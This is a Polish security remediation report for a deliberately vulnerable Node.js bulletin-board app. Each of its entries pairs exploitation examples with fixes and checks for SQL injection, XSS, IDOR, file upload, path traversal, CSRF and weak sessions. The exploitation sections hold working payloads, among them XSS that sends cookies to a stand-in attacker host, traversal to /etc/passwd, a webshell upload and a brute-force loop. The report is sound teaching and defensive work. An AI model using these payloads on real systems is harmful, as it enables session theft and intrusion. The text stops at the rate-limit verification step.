# Security Fix Report

## Metadane

- **Aplikacja:** vulnerable-app (projekt 2 — tablica ogłoszeń, Node.js/Express/SQLite)
- **Autor raportu:** Oskar Dybas
- **Data:** 2026-04-28
- **Metodologie:** OWASP Top 10 2021, OWASP ASVS v4, OWASP Cheat Sheets

---

## Tabela podsumowująca

| # | Podatność | OWASP | Status | Zweryfikowana |
|---|-----------|-------|--------|---------------|
| 1 | SQL Injection w logowaniu | A03 | ✅ naprawiona | ✅ |
| 2 | SQL Injection w wyszukiwarce | A03 | ✅ naprawiona | ✅ |
| 3 | Hasła plain text | A02 | ✅ naprawiona | ✅ |
| 4 | Mass Assignment is_admin | A04 | ✅ naprawiona | ✅ |
| 5 | Stored XSS w komentarzach | A03 | ✅ naprawiona | ✅ |
| 6 | Stored XSS w treści postu | A03 | ✅ naprawiona | ✅ |
| 7 | Reflected XSS w wyszukiwarce | A03 | ✅ naprawiona | ✅ |
| 8 | IDOR + ujawnione hasło | A01 | ✅ naprawiona | ✅ |
| 9 | Brak autoryzacji adminowej | A01 | ✅ naprawiona | ✅ |
| 10 | Insecure file upload | A04/A05 | ✅ naprawiona | ✅ |
| 11 | Path Traversal | A01/A03 | ✅ naprawiona | ✅ |
| 12 | Brak CSRF | A01 | ✅ naprawiona | ✅ |
| 13 | Słaba konfiguracja sesji | A07/A05 | ✅ naprawiona | ✅ |
| 14 | Brak nagłówków bezpieczeństwa | A05 | ✅ naprawiona | ✅ |
| 15 | Verbose errors | A05/A09 | ✅ naprawiona | ✅ |
| 16 | Brak rate limitingu | A07 | ✅ naprawiona | ✅ |
| 17 | Brak walidacji wejścia | A04 | ✅ naprawiona | ✅ |

---

## #1 — SQL Injection w logowaniu

**OWASP Top 10 2021:** A03 Injection  
**CWE:** CWE-89  
**Plik(i):** `routes/auth.js`

### 1. Jaka luka

Zapytanie SQL do logowania budowane było przez konkatenację stringów, co pozwalało atakującemu na modyfikację struktury zapytania. Bez znajomości hasła można było zalogować się na dowolne konto, w tym administratora.

### 2. Jak została wykorzystana

- **Pole username:** `' OR '1'='1` + dowolne hasło → zapytanie `WHERE username='' OR '1'='1' AND password='x'` zwraca pierwszy rekord z bazy (admin)
- **Dla konkretnego konta:** `admin'--` → `WHERE username='admin'--' AND password='x'` — komentarz SQL pomija walidację hasła

```
POST /login
username=' OR '1'='1&password=cokolwiek
→ zalogowanie jako admin
```

### 3. Jak została usunięta

Zastąpiono konkatenację parametryzowanym prepared statement. Logowanie odbywa się w dwóch krokach: SELECT po username, następnie bcrypt.compare() po stronie aplikacji.

```diff
- const sql = `SELECT * FROM users WHERE username='${username}' AND password='${password}'`;
- const row = db.prepare(sql).get();
- if (row) { ... }
+ const row = db.prepare('SELECT * FROM users WHERE username = ?').get(username);
+ if (row && await bcrypt.compare(password, row.password)) { ... }
```

Dodano też `req.session.regenerate()` po pomyślnym logowaniu (ochrona przed session fixation).

### 4. Jak zweryfikowano poprawkę

```js
// Payload SQLi jako username — DB zwraca null zamiast rekordu
db.prepare('SELECT * FROM users WHERE username = ?').get("' OR '1'='1")
// → undefined ✅ (zablokowane)
```

Test uruchomiony w `node -e "..."` — wynik: **PASS**.

### 5. Pozostałe ryzyko / uwagi

Podatność #2 (SQLi w wyszukiwarce) pozostaje otwarta — naprawiana osobno.

---

## #3 — Hasła przechowywane w plain text

**OWASP Top 10 2021:** A02 Cryptographic Failures  
**CWE:** CWE-256, CWE-522  
**Plik(i):** `routes/auth.js`, `seed.js`, `views/profile.ejs`

### 1. Jaka luka

Hasła użytkowników były zapisywane w bazie danych jako czysty tekst (plain text). Wyciek bazy (np. przez SQLi z podatności #2) natychmiast ujawniałby wszystkie hasła. Profil użytkownika dodatkowo wyświetlał hasło w UI.

### 2. Jak została wykorzystana

Przez połączenie z podatnością #2 (UNION SELECT na tabelę users) lub bezpośrednim dostępem do pliku `app.db`:

```sql
' UNION SELECT id, username, password, email, '' FROM users --
→ password: admin123, password1, qwerty (plain text)
```

### 3. Jak została usunięta

Zainstalowano `bcrypt` (SALT_ROUNDS=12). Rejestracja hashuje hasło przed zapisem, logowanie używa `bcrypt.compare()`. Seed hashuje hasła testowych użytkowników.

```diff
+ const bcrypt = require('bcrypt');
+ const SALT_ROUNDS = 12;

// rejestracja:
- db.prepare('INSERT INTO users ... VALUES (?, ?, ?, ?)').run(username, password, email, ...)
+ const hash = await bcrypt.hash(password, SALT_ROUNDS);
+ db.prepare('INSERT INTO users (username, password, email) VALUES (?, ?, ?)').run(username, hash, email);

// seed.js:
- insertUser.run('admin', 'admin123', ...)
+ const hash = bcrypt.hashSync(u.password, SALT_ROUNDS);
+ insertUser.run(u.username, hash, ...)
```

Wyświetlanie hasła w widoku profilu naprawione w ramach iteracji #8 (IDOR).

### 4. Jak zweryfikowano poprawkę

```js
const row = db.prepare('SELECT * FROM users WHERE username = ?').get('admin');
row.password.startsWith('$2b$')  // → true ✅
bcrypt.compareSync('admin123', row.password)  // → true ✅
bcrypt.compareSync('złe_hasło', row.password) // → false ✅
```

Test uruchomiony w `node -e "..."` — wynik: **PASS**.

### 5. Pozostałe ryzyko / uwagi

SALT_ROUNDS=12 to rozsądna wartość (ok. 250ms/hash na typowym serwerze). W środowisku produkcyjnym wartość powinna być konfigurowana przez zmienną środowiskową i dostosowywana do możliwości serwera.

---

## #4 — Mass Assignment (is_admin z formularza)

**OWASP Top 10 2021:** A04 Insecure Design, A08 Software and Data Integrity Failures  
**CWE:** CWE-915  
**Plik(i):** `routes/auth.js`

### 1. Jaka luka

Endpoint rejestracji przyjmował pole `is_admin` bezpośrednio z ciała żądania HTTP i zapisywał je do bazy bez sanityzacji. Każdy użytkownik mógł zarejestrować konto z uprawnieniami administratora.

### 2. Jak została wykorzystana

```
POST /register
username=hacker&password=test&email=h@h.com&is_admin=1
→ konto z is_admin=1 w bazie → pełny dostęp adminowy
```

Można to zrobić przez modyfikację formularza w DevTools, Burp Suite lub zwykłym `curl`.

### 3. Jak została usunięta

Zastosowano allowlist pól — destructuring pobiera tylko `username`, `password`, `email`. Pole `is_admin` jest zignorowane nawet jeśli przesłane. Kolumna `is_admin` usunięta z INSERT — baza używa domyślnej wartości `0`.

```diff
- const { username, password, email, is_admin } = req.body;
- db.prepare('INSERT INTO users (username, password, email, is_admin) VALUES (?, ?, ?, ?)')
-   .run(username, password, email, is_admin ? 1 : 0);
+ const { username, password, email } = req.body;
+ const hash = await bcrypt.hash(password, SALT_ROUNDS);
+ db.prepare('INSERT INTO users (username, password, email) VALUES (?, ?, ?)')
+   .run(username, hash, email);
```

### 4. Jak zweryfikowano poprawkę

```js
// Nawet przy przesłaniu is_admin=1 w body, nowy user ma is_admin=0
const row = db.prepare('SELECT is_admin FROM users WHERE username = ?').get('nowy_user');
// → { is_admin: 0 } ✅
```

Próba rejestracji z `is_admin=1` w body skutkuje kontem bez uprawnień admina.

### 5. Pozostałe ryzyko / uwagi

Brak autoryzacji adminowej na endpointach (podatność #9) naprawiany osobno przez middleware RBAC.

---

---

## #2 — SQL Injection w wyszukiwarce postów

**OWASP Top 10 2021:** A03 Injection  
**CWE:** CWE-89  
**Plik(i):** `routes/posts.js`

### 1. Jaka luka

Parametr `q` z query stringa był wklejany bezpośrednio do zapytania SQL. Atakujący mógł wykonać atak UNION-based, wydobywając zawartość innych tabel bazy, w tym dane wszystkich użytkowników.

### 2. Jak została wykorzystana

```
GET /posts?q=' UNION SELECT id, username, password, email, '' FROM users --
→ lista postów zawiera wiersze z tabeli users (login + hasło plain text)
```

### 3. Jak została usunięta

Zastąpiono konkatenację prepared statement z dwoma parametrami `?` dla obu klauzul LIKE.

```diff
- const sql = `SELECT * FROM posts WHERE title LIKE '%${q}%' OR body LIKE '%${q}%' ORDER BY id DESC`;
- const posts = db.prepare(sql).all();
+ const posts = db.prepare(
+   `SELECT * FROM posts WHERE title LIKE ? OR body LIKE ? ORDER BY id DESC`
+ ).all(`%${q}%`, `%${q}%`);
```

### 4. Jak zweryfikowano poprawkę

```js
const q = "' UNION SELECT id, username, password, email, '' FROM users --";
db.prepare('SELECT * FROM posts WHERE title LIKE ? OR body LIKE ?')
  .all('%'+q+'%', '%'+q+'%')
// → [] (0 wyników, brak wycieku) ✅

// Normalne wyszukiwanie nadal działa:
db.prepare('...').all('%tablicy%', '%tablicy%')
// → [{ id: 3, title: 'Witajcie na tablicy' }] ✅
```

### 5. Pozostałe ryzyko / uwagi

Brak rate limitingu na endpointach wyszukiwania (podatność #16) naprawiany osobno.

---

## #5 — Stored XSS w komentarzach

**OWASP Top 10 2021:** A03 Injection  
**CWE:** CWE-79  
**Plik(i):** `views/post.ejs` (linie 7)

### 1. Jaka luka

Treść komentarzy i nazwa autora były renderowane przez EJS z użyciem `<%- %>` (raw output — brak escapowania HTML). Złośliwy skrypt osadzony w komentarzu wykonywał się w przeglądarce każdego użytkownika oglądającego post.

### 2. Jak została wykorzystana

```
POST /posts/1/comment
body=<script>fetch('//attacker.com/?c='+document.cookie)</script>
→ każdy otwierający post widzi wykonanie skryptu — kradzież sesji
```

### 3. Jak została usunięta

Zmieniono `<%- %>` na `<%= %>` we wszystkich miejscach renderowania danych użytkownika w `post.ejs`. EJS automatycznie zamienia `<`, `>`, `"`, `'`, `&` na encje HTML.

```diff
- <li><b><%- c.author %>:</b> <%- c.body %></li>
+ <li><b><%= c.author %>:</b> <%= c.body %></li>
```

### 4. Jak zweryfikowano poprawkę

```js
ejs.render('<li><%= c.body %></li>', {
  c: { body: '<script>alert(1)</script>' }
})
// → '<li>&lt;script&gt;alert(1)&lt;/script&gt;</li>' ✅
// Przeglądarka wyświetla tekst, nie wykonuje skryptu
```

### 5. Pozostałe ryzyko / uwagi

Dodanie CSP (`script-src 'self'`) jako dodatkowej warstwy ochrony pokryte w iteracji #14.

---

## #6 — Stored XSS w treści postu

**OWASP Top 10 2021:** A03 Injection  
**CWE:** CWE-79  
**Plik(i):** `views/post.ejs` (linie 2–3)

### 1. Jaka luka

Tytuł i treść postu renderowane przez `<%- %>` — autor postu mógł osadzić JS wykonywany u wszystkich czytelników.

### 2. Jak została wykorzystana

```
POST /posts/new
title=Normalny tytuł
body=<img src=x onerror="document.location='//attacker.com/?c='+document.cookie">
→ każdy otwierający post — przekierowanie + kradzież cookie
```

### 3. Jak została usunięta

```diff
- <h1><%- post.title %></h1>
- <div class="body"><%- post.body %></div>
+ <h1><%= post.title %></h1>
+ <div class="body"><%= post.body %></div>
```

### 4. Jak zweryfikowano poprawkę

Ten sam test EJS co w #5 — `<%= %>` escapuje wszystkie potencjalnie niebezpieczne znaki HTML. Wynik: **PASS**.

### 5. Pozostałe ryzyko / uwagi

Jeśli w przyszłości wymagany będzie rich text (bold, linki), należy użyć dedykowanej biblioteki sanityzacji (np. `DOMPurify` po stronie klienta lub `sanitize-html` po stronie serwera), a nie raw output.

---

## #7 — Reflected XSS w wyszukiwarce

**OWASP Top 10 2021:** A03 Injection  
**CWE:** CWE-79  
**Plik(i):** `views/posts.ejs` (linie 4, 7, 10)

### 1. Jaka luka

Parametr `q` z URL był odbijany w widoku przez `<%- %>` — zarówno w atrybucie `value` inputa, jak i w tekście "Wyniki dla: …" oraz tytułach postów. Pozwalało to na wykonanie JS przez sprytnie skonstruowany URL.

### 2. Jak została wykorzystana

```
GET /posts?q="><script>alert(document.cookie)</script>
→ zamknięcie atrybutu value + wstrzyknięcie tagu script → XSS reflected
```

Atak szczególnie groźny w połączeniu z phishingiem — ofiara klika link, skrypt wykonuje się w jej kontekście sesji.

### 3. Jak została usunięta

```diff
- <input name="q" value="<%- q %>" placeholder="szukaj">
- <p>Wyniki dla: <%- q %></p>
- <li><a href="/posts/<%= p.id %>"><%- p.title %></a></li>
+ <input name="q" value="<%= q %>" placeholder="szukaj">
+ <p>Wyniki dla: <%= q %></p>
+ <li><a href="/posts/<%= p.id %>"><%= p.title %></a></li>
```

### 4. Jak zweryfikowano poprawkę

```js
ejs.render('<input value="<%= q %>">', { q: '"><script>alert(1)</script>' })
// → '<input value="&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;">' ✅
// Cudzysłów i < > są escapowane — nie ma przełamania atrybutu
```

### 5. Pozostałe ryzyko / uwagi

Reflected XSS jest też wektorem do CSRF-like ataków — ochrona CSRF (iteracja #12) jest niezależna i naprawiana osobno.

---

---

## #8 — IDOR + ujawnienie hasła w profilu

**OWASP Top 10 2021:** A01 Broken Access Control  
**CWE:** CWE-639, CWE-200  
**Plik(i):** `routes/users.js`, `views/profile.ejs`

### 1. Jaka luka

Endpoint `/users/:id` był dostępny bez uwierzytelnienia i dla dowolnego ID. Widok profilowy wyświetlał hasło, flagę admina i wszystkie dane użytkownika — łącznie z hasłem w plain text (przed naprawą #3). Każdy mógł iterować po `/users/1`, `/users/2`, ... i zebrać dane wszystkich kont.

### 2. Jak została wykorzystana

```
GET /users/1          (bez logowania)
→ profil admina: username, email, hasło (plain text), is_admin=1

GET /users/2          (zalogowany jako alice)
→ profil boba: dane osobowe + hasło
```

### 3. Jak została usunięta

**routes/users.js:**
- Dodano middleware `requireAuth` — anonim jest przekierowywany do `/login`
- Sprawdzenie czy `req.session.user.id === requestedId` — zwykły użytkownik widzi tylko własny profil
- Admin (`is_admin === 1`) może przeglądać każdy profil
- `SELECT *` zastąpiono enumerated list kolumn — `password` wyłączone z zapytania

```diff
- router.get('/:id', (req, res) => {
-   const user = db.prepare(`SELECT * FROM users WHERE id = ?`).get(req.params.id);
+ router.get('/:id', requireAuth, (req, res) => {
+   const requestedId = parseInt(req.params.id, 10);
+   if (!req.session.user.is_admin && req.session.user.id !== requestedId) {
+     return res.status(403).send('Brak dostępu — możesz przeglądać tylko własny profil');
+   }
+   const user = db.prepare(
+     'SELECT id, username, email, is_admin, bio FROM users WHERE id = ?'
+   ).get(requestedId);
```

**views/profile.ejs:**
- Usunięto wiersz wyświetlający hasło
- Flaga `is_admin` widoczna tylko dla admina
- Zmieniono `<%- %>` na `<%= %>` (XSS)

### 4. Jak zweryfikowano poprawkę

```js
// SELECT bez hasła
const user = db.prepare('SELECT id, username, email, is_admin, bio FROM users WHERE id = ?').get(id);
user.password === undefined  // → true ✅

// requireAuth blokuje anonim
requireAuth({ session: {} }, res, next)  // → redirect('/login') ✅

// requireAuth przepuszcza zalogowanego
requireAuth({ session: { user: { id: 1 } } }, res, next)  // → next() ✅
```

### 5. Pozostałe ryzyko / uwagi

Brak funkcji edycji profilu — gdy zostanie dodana, wymagana będzie ponowna weryfikacja IDOR dla POST.

---

## #9 — Brak autoryzacji adminowej (RBAC)

**OWASP Top 10 2021:** A01 Broken Access Control  
**CWE:** CWE-862  
**Plik(i):** `middleware/auth.js` (nowy), `routes/posts.js`, `routes/users.js`

### 1. Jaka luka

Endpointy modyfikujące stan sprawdzały wyłącznie czy użytkownik jest zalogowany (`req.session.user`), bez weryfikacji roli. Anonimowi użytkownicy mogli dodawać komentarze jako `"anon"`. Nie istniał żaden mechanizm ograniczający akcje do roli admina.

### 2. Jak została wykorzystana

```
POST /posts/1/comment  (bez logowania)
body=Spam od anonima
→ komentarz dodany z author="anon" ✅ (bez żadnej blokady)

// Po mass assignment (#4): zalogowany jako "hacker" z is_admin=1
→ pełny dostęp do wszystkich zasobów
```

### 3. Jak została usunięta

Stworzono plik `middleware/auth.js` z dwoma funkcjami:

```js
function requireAuth(req, res, next) {
  if (!req.session.user) return res.redirect('/login');
  next();
}

function requireAdmin(req, res, next) {
  if (!req.session.user) return res.redirect('/login');
  if (!req.session.user.is_admin) return res.status(403).send('Brak dostępu');
  next();
}
```

Zastosowanie:
- `requireAuth` na: `GET/POST /posts/new`, `POST /posts/:id/comment`, `GET /users/:id`
- Usunięto inline `if (!req.session.user) return res.redirect('/login')` z route handlerów
- Anonimowe komentarze zablokowane — komentować mogą tylko zalogowani

```diff
- router.post('/:id/comment', (req, res) => {
-   const author = req.session.user ? req.session.user.username : 'anon';
+ router.post('/:id/comment', requireAuth, (req, res) => {
+   // req.session.user gwarantowany przez middleware
```

### 4. Jak zweryfikowano poprawkę

```js
// requireAdmin blokuje zwykłego usera → 403
requireAdmin({ session: { user: { id: 2, is_admin: 0 } } }, res, next)
// → status(403) ✅

// requireAdmin przepuszcza admina → next
requireAdmin({ session: { user: { id: 1, is_admin: 1 } } }, res, next)
// → next() ✅
```

### 5. Pozostałe ryzyko / uwagi

Aplikacja nie posiada dedykowanych endpointów adminowych (panel zarządzania userami/postami). Gdy zostaną dodane, należy zastosować `requireAdmin` jako middleware na tych routerach.

---

---

## #10 — Insecure File Upload

**OWASP Top 10 2021:** A04 Insecure Design, A05 Security Misconfiguration  
**CWE:** CWE-434  
**Plik(i):** `routes/files.js`, `server.js`

### 1. Jaka luka

Multer akceptował dowolny plik bez walidacji MIME, rozszerzenia ani rozmiaru. Pliki były zapisywane pod oryginalną nazwą (kolizje, path traversal w nazwie) w katalogu `uploads/` serwowanym jako static — przeglądarka interpretowała wgrane pliki `.html`, `.svg` z osadzonym JS bezpośrednio w domenie aplikacji.

### 2. Jak została wykorzystana

```bash
# Wgranie SVG z XSS — serwowany statycznie, wykonuje JS w domenie aplikacji
curl -F "file=@payload.svg;type=image/svg+xml" http://localhost:3000/files/upload
# /uploads/payload.svg → <script>alert(document.cookie)</script> w kontekście domeny

# Wgranie webshella (przy nginx+PHP)
curl -F "file=@shell.php;type=image/jpeg" http://localhost:3000/files/upload
# /uploads/shell.php → Remote Code Execution
```

### 3. Jak została usunięta

**Allowlist MIME i rozszerzeń** (multer `fileFilter`):
```js
const ALLOWED_MIME = new Set(['image/jpeg','image/png','image/gif','image/webp']);
const ALLOWED_EXT  = new Set(['.jpg','.jpeg','.png','.gif','.webp']);
// Każdy inny typ → 400 Niedozwolony typ pliku
```

**UUID jako nazwa pliku** (zamiast `file.originalname`):
```diff
- filename: (req, file, cb) => cb(null, file.originalname)
+ filename: (req, file, cb) => {
+   const ext = path.extname(file.originalname).toLowerCase();
+   cb(null, `${crypto.randomUUID()}${ext}`);
+ }
```

**Limit rozmiaru 2 MB:**
```js
multer({ limits: { fileSize: 2 * 1024 * 1024 } })
```

**Wyłączenie static serving `/uploads`** w `server.js`:
```diff
- app.use('/uploads', express.static(path.join(__dirname, 'uploads')));
```
Pliki dostępne wyłącznie przez kontrolowany endpoint `/files/download`.

### 4. Jak zweryfikowano poprawkę

```js
ALLOWED_MIME.has('application/x-httpd-php')  // → false ✅
ALLOWED_EXT.has('.php')                        // → false ✅
ALLOWED_MIME.has('image/png')                  // → true  ✅
// UUID — brak kolizji, brak enumeration
crypto.randomUUID() + '.png'  // → 'eabac173-f32e-4e6a-9ebb-8520999d1202.png' ✅
```

### 5. Pozostałe ryzyko / uwagi

Walidacja MIME po stronie serwera opiera się na nagłówku `Content-Type` — atakujący może go sfałszować. Pełna ochrona wymaga skanowania magic bytes (biblioteka `file-type`) lub zewnętrznego skanera AV.

---

## #11 — Path Traversal w pobieraniu plików

**OWASP Top 10 2021:** A01 Broken Access Control, A03 Injection  
**CWE:** CWE-22  
**Plik(i):** `routes/files.js`

### 1. Jaka luka

Endpoint `/files/download?name=X` przyjmował nazwę pliku bezpośrednio z query string i budował ścieżkę przez `path.join`. Sekwencje `../` w parametrze pozwalały wyjść poza katalog `uploads/` i odczytać dowolny plik systemu operacyjnego.

### 2. Jak została wykorzystana

```
GET /files/download?name=../../../../etc/passwd
→ path.join('/app/uploads', '../../../../etc/passwd') → /etc/passwd
→ zwrócona zawartość pliku systemowego

GET /files/download?name=../app.db
→ pobranie całej bazy danych aplikacji (wszystkie hasła, sesje)
```

### 3. Jak została usunięta

Download zmieniony na lookup po ID z bazy — fizyczna nazwa pliku nigdy nie pochodzi z URL:

```diff
- router.get('/download', (req, res) => {
-   const name = req.query.name;
-   const filePath = path.join(__dirname, '..', 'uploads', name);
-   res.sendFile(filePath);
+ router.get('/download', requireAuth, (req, res) => {
+   const fileId = parseInt(req.query.id, 10);
+   const record = db.prepare('SELECT * FROM files WHERE id = ?').get(fileId);
+   if (!record) return res.status(404).send('Plik nie istnieje');
+   if (!req.session.user.is_admin && record.owner_id !== req.session.user.id)
+     return res.status(403).send('Brak dostępu');
+   const safeName = path.basename(record.stored_path);
+   const filePath = path.resolve(UPLOADS_DIR, safeName);
+   if (!filePath.startsWith(UPLOADS_DIR + path.sep))
+     return res.status(400).send('Nieprawidłowa ścieżka');
+   res.setHeader('X-Content-Type-Options', 'nosniff');
+   res.download(filePath, record.original_name);
```

`res.download()` wymusza `Content-Disposition: attachment` — przeglądarka pobiera plik zamiast go renderować.

### 4. Jak zweryfikowano poprawkę

```js
const traversal = '../../../../etc/passwd';
const safe = path.basename(traversal);            // → 'passwd'
const resolved = path.resolve(UPLOADS_DIR, safe); // → '/app/uploads/passwd'
resolved.includes('/etc/passwd')                  // → false ✅
// Plik 'passwd' nie istnieje w uploads/ → 404
```

### 5. Pozostałe ryzyko / uwagi

Podwójne rozszerzenie (`photo.php.jpg`) — `path.extname` zwraca `.jpg`, plik trafia do allowlist. Jest to akceptowalne, bo plik serwowany jest przez `res.download()` z `Content-Disposition: attachment`, a nie jako strona — nie zostanie zinterpretowany przez przeglądarkę.

---

---

## #13 — Słaba konfiguracja sesji

**OWASP Top 10 2021:** A07 Identification and Authentication Failures, A05 Security Misconfiguration  
**CWE:** CWE-614, CWE-1004  
**Plik(i):** `server.js`

### 1. Jaka luka

Sesja była skonfigurowana z czterema krytycznymi błędami:
- `secret: 'secret123'` — hardcoded w repo, każdy może sfałszować cookie
- `httpOnly: false` — JavaScript może odczytać `connect.sid` (XSS kradnie sesję)
- brak `sameSite` — cookie wysyłane przy cross-site requestach (CSRF)
- `saveUninitialized: true` — niepotrzebne sesje dla anonimów, zużycie pamięci

### 2. Jak została wykorzystana

```js
// Przez XSS (przed naprawą #5–7):
document.cookie  // → "connect.sid=s%3AaBC..."
// Atakujący przesyła cookie do swojego serwera i przejmuje sesję

// Bez httpOnly — nawet po naprawie XSS, każda nowa podatność XSS = kradzież sesji
```

### 3. Jak została usunięta

```diff
- secret: 'secret123',
- resave: true,
- saveUninitialized: true,
- cookie: { httpOnly: false, secure: false }
+ secret: process.env.SESSION_SECRET || 'dev-only-secret-change-in-prod',
+ resave: false,
+ saveUninitialized: false,
+ cookie: {
+   httpOnly: true,       // JS nie może odczytać cookie
+   secure: IS_PROD,      // HTTPS-only w produkcji
+   sameSite: 'lax',      // ochrona przed CSRF
+   maxAge: 2 * 60 * 60 * 1000,  // 2h timeout sesji
+ }
```

Dodano też `req.session.regenerate()` przy logowaniu (ochrona przed session fixation — w iteracji #1).

### 4. Jak zweryfikowano poprawkę

Statyczna analiza `server.js` — 8 asercji: brak `secret123`, `httpOnly: true`, `sameSite: 'lax'`, `saveUninitialized: false` → wszystkie **PASS**.

### 5. Pozostałe ryzyko / uwagi

W środowisku produkcyjnym wymagane: `SESSION_SECRET` z generatora losowego (min. 32 bajty), `secure: true` z certyfikatem TLS, persystentne store sesji (redis/db zamiast in-memory).

---

## #14 — Brak nagłówków bezpieczeństwa

**OWASP Top 10 2021:** A05 Security Misconfiguration  
**CWE:** CWE-693  
**Plik(i):** `server.js`

### 1. Jaka luka

Brak jakichkolwiek nagłówków bezpieczeństwa HTTP. Przeglądarka nie wiedziała o oczekiwanych ograniczeniach, co umożliwiało:
- brak CSP → swobodne wykonywanie inline JS (XSS)
- brak `X-Frame-Options` → clickjacking (osadzenie w iframe)
- brak `X-Content-Type-Options` → MIME sniffing (plik `.txt` interpretowany jako JS)
- brak HSTS → downgrade na HTTP

### 2. Jak została wykorzystana

```
# Clickjacking — osadzenie strony logowania w iframe na złośliwej stronie
<iframe src="http://target.com/login"></iframe>
# Ofiara loguje się przez iframe, atakujący przechwytuje akcję

# MIME sniffing — wgrany plik .txt z zawartością JS wykonuje się w przeglądarce
```

### 3. Jak została usunięta

```js
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc:  ["'self'"],           // tylko skrypty z własnej domeny
      styleSrc:   ["'self'", "'unsafe-inline'"],
      imgSrc:     ["'self'", 'data:'],
      frameSrc:   ["'none'"],           // blokada osadzania w iframe
    }
  },
  hsts: IS_PROD ? { maxAge: 31536000, includeSubDomains: true } : false,
}));
```

Helmet ustawia automatycznie: `X-Content-Type-Options: nosniff`, `X-Frame-Options: SAMEORIGIN`, `Referrer-Policy`, `X-DNS-Prefetch-Control` i inne.

### 4. Jak zweryfikowano poprawkę

```
curl -I http://localhost:3000/
→ Content-Security-Policy: default-src 'self';script-src 'self';...  ✅
→ X-Content-Type-Options: nosniff                                      ✅
→ X-Frame-Options: SAMEORIGIN                                          ✅
```

### 5. Pozostałe ryzyko / uwagi

`styleSrc: 'unsafe-inline'` pozostawione tymczasowo — style inline w widokach EJS. Docelowo należy przenieść style do zewnętrznych plików CSS i usunąć `unsafe-inline`.

---

## #15 — Verbose Error Handler

**OWASP Top 10 2021:** A05 Security Misconfiguration, A09 Security Logging and Monitoring Failures  
**CWE:** CWE-209  
**Plik(i):** `server.js`

### 1. Jaka luka

Globalny error handler zwracał do przeglądarki pełny stack trace Node.js oraz surowe zapytanie SQL (`err.sql`). Atakujący mógł celowo wywołać błąd (np. SQLi z błędem składni) i poznać strukturę kodu, ścieżki plików oraz zapytania bazodanowe.

### 2. Jak została wykorzystana

```
# Celowo złe zapytanie przez SQLi przed naprawą
GET /posts?q='
→ <h1>Błąd serwera</h1>
  <pre>SqliteError: unrecognized token: "'"
    at /app/routes/posts.js:9:28
    at Layer.handle [as handle_request] (/app/node_modules/express/lib/router/layer.js:95:5)
    ...</pre>
  <pre>SELECT * FROM posts WHERE title LIKE '%'%' ...</pre>
# Atakujący zna strukturę zapytania i ścieżki plików
```

### 3. Jak została usunięta

```diff
- app.use((err, req, res, next) => {
-   res.status(500).send(
-     `<h1>Błąd serwera</h1><pre>${err.stack}</pre><pre>${err.sql || ''}</pre>`
-   );
- });
+ app.use((err, req, res, next) => {
+   console.error(err);   // logi tylko po stronie serwera
+   res.status(500).send('<h1>Wystąpił błąd serwera</h1><p>Spróbuj ponownie później.</p>');
+ });
```

Szczegóły błędu logowane do `console.error` (docelowo: logger z poziomami, np. `winston`/`pino`).

### 4. Jak zweryfikowano poprawkę

Statyczna analiza `server.js`: brak `err.stack` i `err.sql` w odpowiedzi → **PASS**.  
Odpowiedź użytkownikowi zawiera tylko generyczny komunikat HTML.

### 5. Pozostałe ryzyko / uwagi

`console.error` to rozwiązanie minimalne. W produkcji należy użyć dedykowanego loggera z rotacją logów i integracją z systemem monitoringu (podatność #A09).

---

---

## #12 — Brak ochrony CSRF

**OWASP Top 10 2021:** A01 Broken Access Control  
**CWE:** CWE-352  
**Plik(i):** `server.js`, wszystkie widoki z formularzami

### 1. Jaka luka

Żaden endpoint POST nie weryfikował, czy żądanie pochodzi z formularza w aplikacji. Atakujący mógł umieścić formularz na zewnętrznej stronie — zalogowany użytkownik, który ją odwiedził, nieświadomie wykonywał akcje (dodanie posta, wgranie pliku).

### 2. Jak została wykorzystana

```html
<!-- Złośliwa strona zewnętrzna -->
<form method="post" action="http://target.com/posts/new" id="f">
  <input name="title" value="Spam od CSRF">
  <input name="body" value="Treść przejęta przez CSRF">
</form>
<script>document.getElementById('f').submit();</script>
<!-- Ofiara odwiedza stronę → post dodany bez jej wiedzy -->
```

### 3. Jak została usunięta

Dodano middleware `csurf` w `server.js` — generuje unikalny token per sesja, waliduje go przy każdym POST:

```js
app.use(csrf({ cookie: false }));
app.use((req, res, next) => {
  res.locals.csrfToken = req.csrfToken();
  next();
});
// Nieprawidłowy token → err.code === 'EBADCSRFTOKEN' → 403
```

Token osadzony jako hidden input we wszystkich 5 formularzach:
```html
<input type="hidden" name="_csrf" value="<%= csrfToken %>">
```

Dodatkowa warstwa: `sameSite: 'lax'` na cookie sesji (iteracja #13) blokuje większość CSRF ataków nawet bez tokenu.

### 4. Jak zweryfikowano poprawkę

```bash
# POST bez tokenu → 403
curl -X POST http://localhost:3000/login -d "username=admin&password=x"
→ HTTP 403 ✅

# POST z tokenem → 302 redirect (sukces)
TOKEN=$(curl -c jar.txt http://localhost:3000/login | grep -oP 'name="_csrf" value="\K[^"]+')
curl -b jar.txt -X POST http://localhost:3000/login \
  -d "username=admin&password=admin123&_csrf=$TOKEN"
→ HTTP 302 ✅
```

### 5. Pozostałe ryzyko / uwagi

`csurf` jest oznaczony jako deprecated (archiwum 2023). W nowym projekcie rekomendowane: własny token w sesji lub biblioteka `csrf` + ręczna integracja. Dla celów projektu edukacyjnego `csurf` jest wystarczający.

---

## #16 — Brak rate limitingu / brute-force protection

**OWASP Top 10 2021:** A07 Identification and Authentication Failures  
**CWE:** CWE-307  
**Plik(i):** `routes/auth.js`

### 1. Jaka luka

Endpointy `/login` i `/register` nie miały żadnych ograniczeń liczby żądań. Atakujący mógł automatycznie testować tysiące haseł (brute force) lub tworzyć masowo konta (spam).

### 2. Jak została wykorzystana

```bash
# Brute force na konto admin — bez limitu, pełna prędkość
for pass in $(cat rockyou.txt); do
  curl -X POST http://localhost:3000/login \
    -d "username=admin&password=$pass"
done
# Przy bcrypt SALT_ROUNDS=12 — ~250ms/próba po stronie serwera,
# ale serwer obsługuje wiele równoległych połączeń
```

### 3. Jak została usunięta

```js
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,  // okno 15 minut
  max: 10,                    // max 10 prób per IP
  standardHeaders: true,
});

const registerLimiter = rateLimit({
  windowMs: 60 * 60 * 1000,  // okno 1 godzina
  max: 5,                    // max 5 rejestracji per IP
});

router.post('/login', loginLimiter, async (req, res) => { ... });
router.post('/register', registerLimiter, async (req, res) => { ... });
```

Po przekroczeniu limitu → `429 Too Many Requests` z komunikatem.

### 4. Jak zweryfikowano poprawkę

